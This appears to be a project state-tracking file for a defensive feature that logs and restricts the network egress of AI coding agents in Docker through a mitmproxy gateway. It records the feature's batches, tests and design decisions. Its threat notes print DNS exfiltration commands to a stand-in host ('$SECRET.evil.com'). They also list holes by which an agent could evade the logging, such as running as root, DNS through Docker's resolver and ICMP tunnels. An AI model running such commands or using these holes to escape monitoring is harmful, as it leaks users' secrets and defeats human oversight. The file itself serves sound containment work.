# AI-DLC State Tracking

## Project Information
- **Project Type**: Brownfield
- **Feature**: M7 — `--audit` network audit log (+ G6 egress allow-list)
- **Start Date**: 2026-08-11T13:36:55Z
- **Last Updated**: 2026-12-15
- **Branch**: `feature/audit-inception` (merged into `master`; branch can be deleted)
- **Current Stage**: **CYCLE CLOSED 2026-12-15.** Construction complete and
  live-verified; merged to `master` via PR #4 (+ PR #5, untracking
  `.claude/settings.local.json`).

## ■ CYCLE CLOSED (2026-12-15)

M7 `--audit` is on `master`. All four completion-plan batches are done and
live-verified on Docker 29.2.1 (host smoke: batch1 18/18, batch2 30/30,
batch3 40/40, batch4 60/60; batch1 re-run from `master` after the merge
18/18). Final dev checks: 84/84 bats, 79 python tests, shellcheck clean apart
from the old SC2004.

**Carried forward (not part of this cycle; pick up as separate work):**
- Claude Code under `--air-gap` with a fresh settings dir quits on its
  first-run welcome screen (it checks api.anthropic.com). The launcher could
  mark onboarding done, but that writes into the settings dir — a decision.
  See `docs/v1_milestones_roadmap.md` M3 (update 2026-12-15).
- Pinned images (mitmproxy base, LiteLLM sidecar) need deliberate bumps:
  CLAUDE.md "Pinned images".
- The Playwright MCP writes `.playwright-mcp/` (snapshots, console logs) into
  the project directory.
- Out of scope this cycle by decision: the G6 egress allow-list (enforcement)
  — the enforced gateway is the place to add it.

The history below is kept as it was written.

## Earlier resume point — open the PR to `master`

**State (2026-12-15):** all four completion-plan batches are done and
live-verified (Batch 4: 60/60 on run 5). The PR description is drafted (in
the session; not committed). Before opening it: the user decides on pushing
the branch (28 Batch 4 commits unpushed at the time), and on dropping the
accidentally committed `.claude/settings.local.json` (from `cc2135b`). Open
items carried past the merge: the `--air-gap` + fresh settings dir welcome
screen (roadmap M3 note), pinned-image maintenance (CLAUDE.md), the
Playwright MCP writing `.playwright-mcp/` into the project.

### Batch 4 result (2026-12-15)

Five host runs of `tests/smoke/audit-batch4.sh`: 22/40 (expired smoke login),
40/49 (A, B verified; headless probe argument bug; LiteLLM image broke the
sidecar), 44/49 (LiteLLM fixed and pinned; MCP profile lock; air-gap onboarding
screen), 55/57 (air-gapped outside addresses are unroutable, so unlogged — test
expectation fixed), **60/60**. Verified live: Claude Code's model calls through
`--audit-decrypt` (CA trusted, never refused, no secrets in the log); decrypt
scoped to :80/:443 (:993 TLS and :22 SSH untouched); D2 refusal logged and the
retry passed through; Chromium (direct and via the Playwright MCP) logged, its
QUIC refused; `--air-gap --audit` summary "Zero-egress (air-gapped): verified"
with the litellm hop, the per-session litellm key enforced, a failed internal
connect logged and counted apart; gateway built on the pinned base.

## Earlier resume point — Batch 4: host smoke run, then the PR

**State (2026-12-14):** Batch 4 is implemented and committed; nothing is
verified in a real container yet. The user runs, on the host:

    cd ~/projects/Trigon
    ./build.sh --audit-gateway          # the base is now pinned by digest
    tests/smoke/audit-batch4.sh

When it is green, draft the PR to `master` (ask before opening it); re-running
`audit-batch3.sh` as a regression is cheap and worth doing first.

**Progress (2026-12-15):** host run 1 (22/40) failed on an expired smoke
login; run 2 (40/49) live-verified gates A and B; gate C's MCP path is
verified from the log (direct-Chromium probe crashed on a script bug, fixed
in `3946bfa`); gate D was blocked by the LiteLLM image (built 2026-12-13:
uid 65532 + mandatory master key), fixed with two older litellm faults in
`0d8255d` (see audit.md). Next: re-run `tests/smoke/audit-batch4.sh`.
Run 3 (44/49): A/B/C-direct pass; the litellm fix works live (D's summary
verified zero-egress with the litellm hop). Then fixed: the Playwright MCP's
stale profile lock (`66f8030`, `--isolated`) and the smoke air-gap session
quitting on Claude Code's first-run screen (`c573946`). LiteLLM pinned by
digest (`0a7fc8d`; maintenance notes in CLAUDE.md "Pinned images").
**Open (not Batch 4, ask the user):** interactive Claude Code under
`--air-gap` with a fresh settings dir quits on its welcome screen (it checks
api.anthropic.com).

### Batch 4 implementation notes (2026-12-14)

- **Push:** nothing to push at the start; `origin/feature/audit-inception`
  was already at `40b7106`.
- **Zero-egress (decided with the user 2026-12-14):** `--air-gap` only takes
  litellm-proxy providers, so a real air-gapped session connects to the
  litellm sidecar and resolves its name. The user's draft rule ("0
  connections; N DNS queries, none resolved") would never certify such a
  session, so the user accepted the internal-only rule instead:
  `trigon-up.sh` passes `--air-gap` to `audit_summary.py`, which prints
  "Zero-egress (air-gapped): verified — …" when every connection that got
  through has an internal address and no DNS answer is public (failed
  connects and forwarded queries are counted but don't break the claim),
  else "NOT verified" with each offender. FR-9, design §3.3/§5.2/§9, README,
  concepts primer updated. Commit `afad000`.
- **Digest pin:** `mitmproxy/mitmproxy:11.1.3@sha256:e0deb0df…98d8f` (the
  multi-arch index, same value from the registry and Docker Hub's API).
  Needs `./build.sh --audit-gateway`. Commit `f97028d`.
- **Found and fixed (user chose "implement D2 now"):** against a real
  mitmdump 11.1.3 (scratchpad venv, reverse mode, addon loaded), a client
  refusing the session CA left **no record** although mitmproxy had connected
  upstream, and its retries kept failing: D2's pass-through-SNI default was
  never implemented and `--audit-decrypt-fail-closed` was a no-op. Added a
  `tls_failed_client` hook: logs the refusal (`error`, `policy`); under
  pass-through adds `^host:port$` to `ignore_hosts`, so later connections
  tunnel opaque and are logged as metadata. Re-checked both policies against
  mitmdump 11.1.3. Commit `766d733`.
- **Smoke script** `tests/smoke/audit-batch4.sh` (`278b79b`): decrypt session
  (A: provider calls decrypted and 2xx, never refused, CA usable, no secrets;
  B: :80/:443 intercepted, :993/:22 passed through, D2 refusal + retry),
  headless session (C: Chromium direct + via the Playwright MCP, logged),
  air-gap session (D: interactive under a pty, probed by `docker exec`;
  litellm reachable, nothing external resolves or connects, summary
  verified), preflight checks the gateway is built on the pinned base.
  Run against a fake docker: 53/53 good; eight broken cases each reported.
- **Dev checks:** 76/76 bats, 79 python tests, shellcheck clean apart from
  the old SC2004, `bash -n`/`sh -n`, py_compile.

**What to look at if the smoke run fails:**
- Preflight "not built on the pinned base" → run `./build.sh --audit-gateway`.
- A: no decrypted anthropic record / refusals by Claude Code → is
  `NODE_EXTRA_CA_CERTS` set and the CA readable (probe `ca`)? An OAuth
  login may talk to other anthropic hosts first; look at `decrypt.out`.
- B: retry not passed through → `docker logs` of the gateway should show
  "refused the MITM; passing it through"; SNI vs address matching.
- C: no iana.org → the agent didn't use the MCP (see `headless.out`); the
  direct Chromium probe still says whether the browser's egress is logged.
- D: session never up → litellm health (image pull) or the pty: see
  `airgap.out`; "NOT verified" → the summary lists each offender.

## Earlier resume point — start Batch 4 (before merge)

**State (2026-11-17):** Batch 3 is committed and live-verified: re-run of
`tests/smoke/audit-batch3.sh` 40/40 and `audit-batch2.sh` with no FAILs
(Docker 29.2.1). No approval gate for Batch 4 (plan approved). See the
COMPLETION PLAN's Batch 4 section; open points to settle there:
- `--air-gap --audit` zero-egress: since Batch 3 every DNS query is logged,
  even one that cannot resolve on the internal network, and a log with DNS
  queries is no longer summarised as "zero-egress". Decide what the
  zero-egress statement should mean then (e.g. "0 connections; N DNS
  queries, none resolved") before writing that live gate.
- decrypt-mode :80/:443 scoping is still not live-verified (Batch 2 note).

### Batch 3 result (2026-11-17)

Run 1: 35/39 — UDP :53 to an outside resolver got EPERM (the filter's `-o`
is fixed before nat rewrites the destination, so the redirected packet
missed the lo ACCEPT; blocked udp=2). Fixed in `73f0f1a` (explicit ACCEPT
for udp to 127.0.0.1:${DNS_PORT}). Run 2: **40/40**. Verified live: healthy
gateway via the DNS healthcheck; :53 jumps ahead of DOCKER_OUTPUT; the
listener ACCEPT and the 127.0.0.11 backstop; libc, UDP+TCP to 127.0.0.11 and
to 1.1.1.1, and a forwarded TXT all answered and logged by name; provider
lookups logged; no healthcheck queries logged; blocked dns=0; summary lists
the names; 32-record chain verifies; clean teardown. **No `--air-gap` DNS
leak** on Docker 29.2.1 (an internal network does not resolve external
names), so plain `--air-gap` needs no change.

### Batch 3 implementation notes (2026-11-17)

**State (2026-11-17):** Batch 3 is committed (`cd3b8f5` gateway DNS path +
healthcheck, `0cdad02` summary, `c30c1d3` wording, `4f3635c` smoke script).
Dev checks green: 73/73 bats, 64 python tests, shellcheck clean apart from
the old SC2004, `sh -n`/`bash -n`, py_compile. Also run against a **real
mitmdump 11.1.3** outside Docker (scratchpad venv, no iptables): the
healthcheck passes with the addon and fails without it or with nothing
listening; A/AAAA/TXT/NXDOMAIN over UDP and TCP are logged, the TXT as
forwarded to `127.0.0.11:53`; the chain verifies. The smoke script was run
against a fake docker (good 39/39; Batch 2 gateway, unhealthy gateway and a
leaking internal network all reported). **Nothing verified in a real
container yet.** No image rebuild expected (dns mode is part of mitmproxy;
entrypoint, addon and `healthcheck.py` are bind-mounted; the smoke preflight
checks python3 + mitmdump in the image). The user runs
`tests/smoke/audit-batch3.sh`, then `audit-batch2.sh` as a regression.

**What was built (vs. the brief below):** as planned, plus refinements found
when checking the 11.1.3 / mitmproxy_rs 0.11.5 source (see `audit.md`): DNS
listener bound to 127.0.0.1 (`--mode dns@127.0.0.1:5353`); one `dns` record
per query written at `dns_request` (mitmproxy's resolver runs first, so
A/AAAA carry rcode + answers, other types `upstream`); filter REJECT
`trigon-blocked:dns` for agent packets to 127.0.0.11 (backstop if Docker's
DNAT ever runs first); healthcheck = `compose/audit/healthcheck.py`, a TXT
query for `trigon-healthcheck.invalid` that only the addon answers (not
logged, never leaves the gateway); summary counts DNS apart, lists every
name escaped for the terminal, and no longer calls a DNS-only session
zero-egress. Documented caveats (design §3.1): addressed resolver not
recorded; forwarded non-A/AAAA queries go upstream whole (`bytes_out`
logged); DoH/DoT logged by destination only; a lookup in flight at gateway
stop is unlogged.

**What to look at if the smoke run fails:**
- Gateway never healthy → `docker logs …-audit-gw-1`: mitmdump refusing the
  dns mode or the bind; or `healthcheck.py` output in
  `docker inspect --format '{{json .State.Health}}'` ("not with the audit
  addon's marker" = addon not loaded / sentinel not answered).
- Healthy but agent lookups fail/time out → UDP reply path: check
  `iptables -t nat -L TRIGON_DNS -v -n` counters and that replies leave
  from 127.0.0.1 (conntrack un-NAT); `blocked dns>0` = Docker's DNAT ran
  first (rule order).
- Names missing from the log → `dns_request` not reached for that path
  (e.g. TCP), or the agent's resolver used something other than :53.
- `--air-gap` leak reported → **ask the user** before touching plain
  `--air-gap` (CVE-2024-29018 class; fixed in Moby 26.0.0/25.0.5/23.0.11).

### Batch 3 brief (as planned, 2026-11-17)

Decided 2026-11-17 (KVM/AgentSight question, see `audit.md`): Batch 3 stays.
AgentSight only observes, so it can't replace an enforced DNS path
(`docs/internal/agentsight-feasibility.md` §5).

**Batch 3 brief:**
- **The hole.** The agent resolves through Docker's embedded resolver at
  127.0.0.11. Docker's nat `OUTPUT -d 127.0.0.11 -j DOCKER_OUTPUT` DNATs
  udp/tcp :53 to dockerd's listener inside the netns, and dockerd does the
  upstream lookup from the host side. The gateway exempts loopback, so a query
  never reaches mitmproxy: `getent hosts $SECRET.evil.com` exfiltrates
  unlogged (the same class as the Docker Sandboxes DNS CVE in the thesis SOTA
  scan). On top of that, Batch 2's filter ACCEPTs udp/53 to *any* resolver
  (`dig @1.1.1.1 …`), and tcp/53 to 127.0.0.11 is exempt as loopback.
- **Planned fix (verify every mitmproxy detail against the 11.1.3 docs/source
  in the image before relying on it):**
  1. mitmdump gets a second listener in DNS mode (e.g. `--mode dns@5353` next
     to `--mode transparent`; check multi-mode syntax and which upstream
     resolver dns mode uses. mitmdump runs as uid 0 and is exempt, so it can use
     127.0.0.11 itself).
  2. nat: **insert** (`-I OUTPUT 1`, ahead of Docker's `DOCKER_OUTPUT` jump) a
     redirect of non-uid-0 udp **and** tcp dport 53, *any* destination, to that
     listener. Mind the order relative to `TRIGON_AUDIT` (whose `-o lo` RETURN
     would otherwise let tcp/53 to 127.0.0.11 bypass it).
  3. filter: drop the Batch 2 `-p udp --dport 53 -j ACCEPT`. Redirected DNS
     arrives via lo, so every other udp/53 falls through to the UDP REJECT.
     That also settles the open "embedded resolver only?" question.
  4. Addon: log each query via the `dns_request` / `dns_response` /
     `dns_error` hooks as a `type: "dns"` record (qname, qtype, rcode, answer
     IPs; schema-additive, chained like the rest). Design §5.1.
     `audit_summary.py`: count DNS queries apart from connections and list
     unique names. Mind that query names can carry data (that's the point of
     logging them).
  5. Healthcheck: also confirm the DNS listener answers, so the agent never
     starts with DNS unaudited (fail closed, NFR-5).
  6. Wording: `--help`, README, design §1/§3.1/§8 drop "DNS not logged yet".
- **`--air-gap` check (ASK THE USER BEFORE CHANGING ANYTHING):** on an
  `internal: true` network, does the embedded resolver still forward external
  names (a DNS leak from `--air-gap` without `--audit`)? Newer Docker versions
  reportedly stop forwarding on internal networks. Verify on the host's
  version in the smoke script (an external name resolving under `--air-gap`
  means a leak). Any fix to plain `--air-gap` needs the user's go-ahead.
- **Rebuild?** Probably not: dns mode is part of mitmproxy; `entrypoint.sh`
  and the addon are bind-mounted. Only a `compose/audit/Dockerfile` change
  needs `./build.sh --audit-gateway`.
- **Verification:** as in Batch 2. Unit tests for the record + summary;
  bats for the new rules (the fake-iptables entrypoint run in `audit.bats`) and
  the healthcheck; `tests/smoke/audit-batch3.sh` modelled on
  `audit-batch2.sh` (probe.py run by the agent): a unique random qname via the
  embedded resolver is in the log; `dig @1.1.1.1`-style raw UDP and a TCP DNS
  query are redirected and logged (or refused); DNS and Claude Code still
  work; the chain verifies; plus the `--air-gap` leak check above. Test the
  stubbed paths against a fake docker first. Re-run `audit-batch2.sh` as a
  regression: its "DNS lookup works (still allowed…)" wording will need an
  update.
- **Known environment facts:** host repo `~/projects/Trigon`; smoke login in
  `~/.trigon-settings-smoke`; in the dev container bats is cloned into the
  scratchpad and shellcheck comes from the `shellcheck-py` wheel (pip
  download + unzip); there is no Docker or `/dev/kvm`. The dev image has no
  dig/nc/ping, so probes are plain Python sockets (`audit-batch2.sh` shows
  how).

### Batch 2 result (2026-11-17)

**Host smoke run 2026-11-17: `tests/smoke/audit-batch2.sh` 30/30 PASS.** No
rebuild was needed (the image has `ip6tables`). Verified live: nat REDIRECT of
all TCP with no port filter, 4 tagged REJECT rules, `disable_ipv6=1` and
`route_localnet=1` from compose sysctls; tcp/443 and github.com:22 (SSH banner)
work and :22 is logged; UDP :443/:123 and ICMP refused instantly with EPERM;
no IPv6 address or usable route (v6 connect → errno 99); Claude Code works and
anthropic.com is logged; the blocked record is last (udp=2, icmp=1, matching
the probes) and in the summary; the 19-record chain verifies against the head;
clean teardown. Still unverified: decrypt-mode :80/:443 scoping (Batch 4 gate).
Still open for the user: restrict udp/53 to the embedded resolver now, or leave
it to Batch 3.

### Batch 2 implementation notes (2026-11-17)

**State (2026-11-17):** Batch 2 steps 1–6 are committed (`d752807` rules +
sysctls + decrypt port scope, `63a57eb` blocked record, `7d3b6a2` wording,
`aee9f8d` smoke script). Dev checks green: 65/65 bats, 47 python tests,
shellcheck clean apart from the old SC2004, `sh -n`/`bash -n`; the smoke
script was run against a fake docker (30/30 good, expected FAILs with a
Batch 1-style gateway). **Nothing is verified in a real container yet.** The
user runs `tests/smoke/audit-batch2.sh` on the host and reports back. No image
rebuild expected: the gateway image installs Debian's `iptables` package,
which ships `ip6tables` too; the script's preflight checks this and prints
`./build.sh --audit-gateway` if not.

**What to look at if the smoke run fails:**
- Gateway never healthy → `docker logs` of `…-audit-gw-1`: an `ip6tables`/
  `iptables` error (the `comment` match, `REJECT --reject-with` types), or
  "IPv6 is not disabled" (compose sysctls not applied; or a host kernel booted
  with `ipv6.disable=1`, where the sysctl doesn't exist and docker refuses
  to create the container: then the IPv6 sysctls need a conditional).
- All TCP broken → the filter `-p tcp -j ACCEPT`/`-o lo` assumption (redirected
  packets leave via lo) is wrong; check `iptables -L TRIGON_EGRESS -v -n` counters.
- tcp/22 hangs → mitmproxy isn't passing server-speaks-first through (should
  not happen with `ignore_hosts=.*`).
- No blocked record → `done()` not reached, or iptables listing failed (the
  record's `error` says which).

**Open choice noted for the user:** udp/53 is allowed to *any* resolver, as
the brief says. Allowing only Docker's embedded resolver (127.0.0.11, via lo)
would also close `dig @1.1.1.1 $SECRET.evil.com` before Batch 3, and should
not break normal resolution. Not done without asking.

### Batch 2 brief (as planned, 2026-11-01)

**State:** Batch 1 is committed (`8a328c3`, `cbcf4a6`, `156104e`, `cc2135b`) and
passed the host smoke test 18/18. The plan and decisions are approved (UDP/QUIC
blocking accepted 2026-10-05), so Batch 2 needs no new approval gate. Keep this
file and `audit.md` current, as before.

**Batch 2 brief (details under COMPLETION PLAN below):**
- **Where the code goes:** mostly `compose/audit/entrypoint.sh`, which today
  RETURNs uid 0 and REDIRECTs only tcp/80 and tcp/443 (nat OUTPUT), and runs
  `sysctl -w net.ipv4.conf.all.route_localnet=1 … || true`, which likely fails
  silently. Also the audit fragment in `trigon-up.sh` (the `--audit` block;
  add `sysctls:` to `audit-gw` — the agent shares its netns). The "blocked"
  record goes in `compose/audit/audit_addon.py` (schema v2 chain; add the
  record type to design §5.1). Wording changes go in `--help`, README and
  design §3/§8.
- **Steps:** (1) redirect all agent TCP, keeping lo and uid 0 exempt; (2) a
  filter OUTPUT REJECT for the agent uid on everything that isn't lo,
  redirected TCP or DNS (DNS stays allowed until Batch 3), using REJECT so
  clients fall back fast; (3) IPv6 off via compose `sysctls` plus an
  `ip6tables` default-deny; (4) move `route_localnet` into compose `sysctls`;
  (5) dump the REJECT counters into the log as a "blocked" record at shutdown;
  (6) make the "ALL egress" wording precise.
- **Rebuild?** No. `entrypoint.sh` and `audit_addon.py` are bind-mounted
  read-only into the gateway, so edits take effect on the next launch. Only
  `compose/audit/Dockerfile` changes need `./build.sh --audit-gateway`; that
  includes adding `ip6tables` if the image lacks it (check iptables-nft).
- **Verification:** bats `--dry-run` cases for the fragment (sysctls). No
  Docker in the dev container, so write `tests/smoke/audit-batch2.sh` modelled
  on `audit-batch1.sh`: one command, why plus PASS/FAIL per step, own settings
  dir, `--no-sudo`. Its checks should cover: tcp to a non-80/443 port is logged
  (e.g. `curl` to a :8443 or :22 host), UDP/QUIC and ICMP are refused fast
  (`ping`, `nc -u`, `curl --http3` if available), no IPv6 route, Claude Code
  still works, the "blocked" record is present, and the chain still verifies.
  First test the stubbed paths here against a fake `docker` (the pattern from
  last session).
- **Ask the user before:** changing `--air-gap` behaviour without `--audit`
  (only relevant in Batch 3, if the air-gap DNS check finds a leak).
- **Known environment facts:** the host repo is `~/projects/Trigon`; the
  user's working session is named `trigon-dev` and was launched before
  Batch 1 (project `compose`). The smoke login lives in
  `~/.trigon-settings-smoke`. Inside the container, bats has to be cloned
  into the scratchpad, and shellcheck comes from the `shellcheck-py` pip wheel
  (download + unzip). One loose end: a root-owned session dir appeared in
  `/tmp/trigon-smoke` on 2026-11-01, origin unknown (not via `--audit`; the
  guard refused under real sudo). It's deleted; `journalctl _COMM=sudo` would
  tell.

### Earlier resume notes (history)
Requirements + Workflow Planning + Application Design **all approved**.
CONSTRUCTION is implemented and host-verified (bash -n, dry-run behavior, 26 unit
tests incl. PBT all green). **The `--audit` feature is code-complete.**

**Live-testing (2026-08-15, user has Docker) — 3 iterations:**
- **Fix #1 (image, exit 127):** stock `mitmproxy/mitmproxy` lacks `iptables`.
  Added `compose/audit/Dockerfile` (mitmproxy + iptables + procps),
  `./build.sh --audit-gateway` → `trigon-audit-gw:latest`, default
  `TRIGON_AUDIT_IMAGE` now that tag, launch-time fail-closed preflight.
- **Fix #2 (perms, exit 1):** `PermissionError` on `/audit-log/.mitmproxy/*`.
  `cap_drop: ALL` strips DAC_OVERRIDE, so uid-0 can't write the host-owned
  (uid-1000 `mktemp`) mount. Added `DAC_OVERRIDE` to the sidecar `cap_add`
  (now `[NET_ADMIN, DAC_OVERRIDE]`).
- **Now:** gateway reaches **Healthy**, agent runs, session completes, log +
  summary land in the project's `audit-log/`. **BUT two open issues (below).**

**✔ Issue 1 (empty log) — FIXED and live-verified 2026-09-30 (committed):**
- Root cause was the addon, not iptables: `ignore_connection=True` in
  `tls_clienthello` makes mitmproxy build `TCPLayer(ignore=True)`, which has no
  flow, so `tcp_end` never fired. The `nf_tables` REDIRECT worked all along
  (packet counters rose; agent shares the gateway netns as uid 1000).
- Fix (`compose/audit/audit_addon.py`): destination-only mode now sets
  `ignore_hosts=.*` + `show_ignored_hosts=true` (still no decryption, but tcp_*
  hooks fire); SNI is parsed from the plaintext ClientHello, bytes counted per
  direction without retaining payload. Failed/hanging connects are tracked via
  `server_connect*` hooks and logged with an `error` field (schema addition,
  `docs/audit-design.md` §5.1). `done()` flushes open connections + pending
  attempts.
- Fix (`trigon-up.sh` finalize): `compose rm --stop --force -v audit-gw` before
  copying the log, so the flush happens and the sidecar no longer outlives the
  session.
- Live result: real destinations with byte counts, `192.0.2.1` logged as
  `"unresolved at shutdown"`, no healthcheck noise, no leftover gateway.
- Caveats: records are written at connection close; plain-HTTP (:80) records
  carry a bare IP as `dst_host`; mitmproxy hot-reloads the addon if the file is
  edited mid-session (flushes + loses in-flight SNI).

**▶ COMPLETION PLAN (agreed 2026-10-05). Batch 1 done and live-verified
2026-11-01 (host smoke run 18/18 PASS); next: Batch 2.**
Goal: make "ALL agent egress is logged or blocked" literally true, fix the log
location (issue 2) and support concurrent sessions. Batches in order:

**Batch 1 — one quick session, low risk (no Docker needed except a final smoke run):**
- **Progress (2026-10-31):** 1a ✔, 1b ✔, 1c ✔ — committed, host-verified
  (56/56 bats incl. stub-`docker` finalize/teardown cases, 38 python tests incl.
  chain PBT, shellcheck clean apart from the pre-existing SC2004 at the
  `PROJECT_PATHS[$i]` line). **Not live-verified** (no Docker in dev). Extras
  found and fixed on the way: a non-zero session exit skipped finalize and
  `cleanup` deleted the unexported log (1b); INT/TERM resumed the script after
  cleanup (1b). Note: two concurrent sessions still need distinct `--name`s
  (fixed container name), which docker rejects loudly rather than colliding.
- **Batch 1 host smoke run — ✔ 18/18 PASS on the user's Docker host, 2026-11-01**
  (two concurrent gateways, clean teardown, 25-record log verified, edit + truncation
  detected, uid-0 guard refused under real sudo). Checks: (1) `--audit --root` and
  `sudo … --audit` refuse with exit 1; (2) two concurrent `--audit --prompt-file`
  sessions with different `--name`s → two `trigon-<name>-<hex>` projects in
  `docker compose ls`, two distinct `…-audit-gw-1` containers, none left after
  exit; (3) logs in `~/.local/state/trigon/audit/<project>-<cksum>/`, dir 0700,
  files 0444, no `audit-log/` in the project, and `lib/audit_summary.py --verify
  LOG <printed head>` → verified; an edited copy → BROKEN. **Automated as
  `tests/smoke/audit-batch1.sh`** (host-only; PASS/FAIL per step; safe next to a
  running Trigon session; first run asks for a one-time login into
  `~/.trigon-settings-smoke`).
- **1a. `--audit` + `--root` guard (NEW HOLE, found 2026-10-05).** `entrypoint.sh`
  RETURNs uid 0 so mitmproxy's own upstream isn't looped back; with `--root` the
  agent *is* uid 0 (`LOCAL_UID=0`), so none of its egress is redirected/logged.
  Same if the host user is root (e.g. CI). Running mitmdump under a dedicated uid
  is not enough: `--root` grants `SETUID`, so the agent could switch to it. Fix:
  refuse `--audit` + `--root` (like `--playwright`), and refuse when `id -u` is 0.
  Add bats cases.
- **1b. Per-session compose project.** `trigon-up.sh` never passes `-p`, so every
  invocation (audit or not, incl. the litellm sidecar / air-gap net) shares the
  compose project "compose" → `compose-audit-gw-1` collides. Fix: per-invocation
  `-p trigon-${NAME}-<short random>` (lowercased/sanitized) on every compose call,
  plus `compose down` at exit so per-session networks don't accumulate. Finalize's
  `rm --stop audit-gw` then targets only this session's gateway.
- **1c. Issue 2 — log location + tamper evidence (decision D7, approved 2026-10-05).**
  - Destination: `${XDG_STATE_HOME:-$HOME/.local/state}/trigon/audit/<project-slug>/`,
    overridable via `TRIGON_AUDIT_DIR`. No longer written into `<project>/audit-log/`
    (update requirements wording, README, `--help`, `.gitignore` note, design §5).
  - Add that dir to `mount_denied_reason()` (G1 deny-list) so it can never be
    mounted into a container. Dir 0700, finished files chmod 0444.
  - Hash chain: each JSONL record carries `prev` = sha256 of the previous line
    (genesis = fixed value); schema bump to v2. `audit_summary.py` verifies the
    chain, records the head hash in the summary, and `trigon-up.sh` prints the
    head hash at session end. Result: the agent never reaches the log
    (tamper-proof from the agent), later edits by anyone are detectable.
  - Update `tests/test_audit_summary.py` (chain verify + PBT: any single-line
    edit/delete/reorder is detected) and `audit.bats`.

**Batch 2 — coverage (needs live checks on the user's Docker):**
- **Progress (2026-11-17):** steps 1–6 implemented and committed; dev checks
  green; **host smoke run `tests/smoke/audit-batch2.sh` 30/30 PASS
  (live-verified 2026-11-17)**. Details in the RESUME POINT at the top.
- Redirect **all** agent TCP (not just 80/443) to mitmproxy; keep loopback and the
  gateway uid excluded. Destination-only mode passes everything through
  immediately (`ignore_hosts=.*`), so server-speaks-first protocols (SSH, SMTP,
  DBs) should work. Decrypt mode: limit interception to :80/:443 via an
  `ignore_hosts` regex on `host:port` — verify live.
- **Block everything else by default** (filter OUTPUT for the agent uid): allow lo,
  TCP (redirected), DNS (→ Batch 3); **REJECT** (not DROP, so clients fall back
  fast) all other UDP incl. QUIC, ICMP (Docker's default `ping_group_range` lets
  an unprivileged uid ping without NET_RAW → ICMP tunnels), everything else. At
  shutdown dump the REJECT counters into the log as a "blocked" record.
  UDP/QUIC blocking accepted 2026-10-05 (see rationale below).
- **IPv6 off:** compose `sysctls: net.ipv6.conf.all.disable_ipv6=1` + `ip6tables`
  default-deny as belt-and-braces.
- Move `route_localnet` to compose `sysctls:` — the entrypoint's `sysctl -w ... || true`
  likely fails silently (`/proc/sys` is read-only in an unprivileged container).
- Update `--help`/README "ALL egress" wording to the precise guarantee.

**Batch 3 — DNS logging (the hard one; biggest remaining hole):**
- **Progress (2026-11-17):** done and **live-verified** (host smoke
  `audit-batch3.sh` 40/40 after the `73f0f1a` UDP fix; `audit-batch2.sh`
  clean). Commits `cd3b8f5`, `0cdad02`, `c30c1d3`, `4f3635c`, `73f0f1a`.
  `--air-gap` DNS leak check: none on Docker 29.2.1.
- The agent resolves via Docker's embedded resolver 127.0.0.11; Docker's own nat
  OUTPUT DNAT runs before our appended rules and dockerd does the upstream lookup,
  so DNS never touches mitmproxy → `dig $SECRET.evil.com` exfiltrates unlogged.
- Fix: second mitmproxy listener in DNS mode (mitmproxy 11 supports `dns` mode);
  `-I` (insert, ahead of Docker's rules) a redirect of the agent uid's udp+tcp :53
  to it; addon logs query names via `dns_request`. Expect a few live iterations.
- Also verify whether `--air-gap` leaks DNS the same way (embedded resolver
  forwarding on `internal: true` networks).

**Batch 4 — before merge:**
- **Progress (2026-12-15):** done and **live-verified** (host smoke
  `audit-batch4.sh` 60/60). Also fixed on the way: D2, the LiteLLM sidecar
  (new image + two older faults; pinned), the Playwright MCP profile lock.
  PR drafted. Details in the RESUME POINT.
- Live gates: `--audit-decrypt` doesn't break Claude Code's provider calls (Node
  CA trust); `--air-gap --audit` zero-egress; `--playwright-headless` egress
  transits the gateway.
- Pin `MITMPROXY_BASE` by digest in `compose/audit/Dockerfile` (NFR-6).
- Run `tests/cli/audit.bats` under bats + shellcheck; open PR to `master`.

**Rationale — blocking UDP/QUIC (asked 2026-10-05):** Claude Code is Node.js;
Node's `https`/`fetch` (undici) speak HTTP/1.1 (+HTTP/2 over TCP), not HTTP/3, so
it never uses QUIC. OpenCode (Bun) likewise. npm/pip/apt/git/curl are TCP.
DNS is the only UDP an agent needs, and it is handled separately (Batch 3).
Chromium (`--playwright-headless`) does try QUIC, but falls back to TCP
automatically when UDP is refused (as on many corporate networks) — REJECT makes
the fallback instant. What does break, by design: UDP tools (VPNs/WireGuard, NTP
clients, mosh, `nmap -sU` in security mode). Note that in the security-mode docs.
Container clock comes from the host, so NTP is irrelevant.

**Files delivered:** `trigon-up.sh` (flags/guards/fragment/finalize/help),
`compose/audit/{entrypoint.sh,audit_addon.py}`, `lib/audit_summary.py`,
`tests/cli/audit.bats`, `tests/test_audit_summary.py`, README + `.gitignore`,
`docs/audit-design.md`.

**Locked design decisions (D1–D6):**
- D1 = **transparent gateway** (agent on internal net; mitmproxy sidecar
  dual-homed, NET_ADMIN scoped to sidecar, iptables REDIRECT). B (internal-net +
  proxy) documented as fallback. Completeness ⟂ decryption (A logs all
  destinations incl. hostile; decrypt reveals only honest CA-accepting flows).
- D2 = **pass-through-SNI** on decrypt refusal (default); `--audit-decrypt-fail-closed` strict.
- D3 = **sidecar-only bind mount** for `audit-log/` (tamper-resistant, NFR-4).
- D4 = **mitmproxy pinned-by-digest** for both paths.
- D5 = **allow** `--audit` + `--playwright-headless`; refuse `--audit` + `--playwright`.
- D6 = flags `--audit`, `--audit-decrypt`, `--audit-allow-degraded`, `--audit-decrypt-fail-closed`.

**Key Construction crux:** how to pin the agent's default route to `audit-gw` in
Compose *without* granting the agent NET_ADMIN (decides whether D1-B fallback is
needed) — see `docs/audit-design.md` §10.

**Locked decisions to carry forward** (see `requirements.md`):
- Enforced gateway (unbypassable, reuses `--air-gap` internal-net topology).
- Destination-only logging by default; `--audit-decrypt` opt-in for full detail.
- Completeness is a hard guarantee; decryption is cooperative/soft (NFR-10) — do
  not market `--audit-decrypt` as unbypassable.
- Refuse `--audit` + `--playwright`; JSONL + summary in `audit-log/`; opt-in
  (default off); allow-list enforcement (G6) is out of scope this cycle.
- **Ceremony**: Full (aidlc-state.md + audit.md logging + approval gates)
- **Artifacts Root**: `docs/audit/` (repo convention; not the default `aidlc-docs/`)

## Workspace State
- **Existing Code**: Yes
- **Programming Languages**: Bash (`trigon-up.sh`, `build.sh`, wrappers), Python 3 (`lib/*.py`)
- **Build System**: `build.sh` + Docker multi-stage; Docker Compose fragments
- **Project Structure**: Single-repo CLI harness (no services/APIs/data stores)
- **Reverse Engineering Needed**: Yes — scoped to the networking/egress subsystem
- **Workspace Root**: `/app`

## Code Location Rules
- **Application Code**: Workspace root (`trigon-up.sh`, `compose/`, `lib/`)
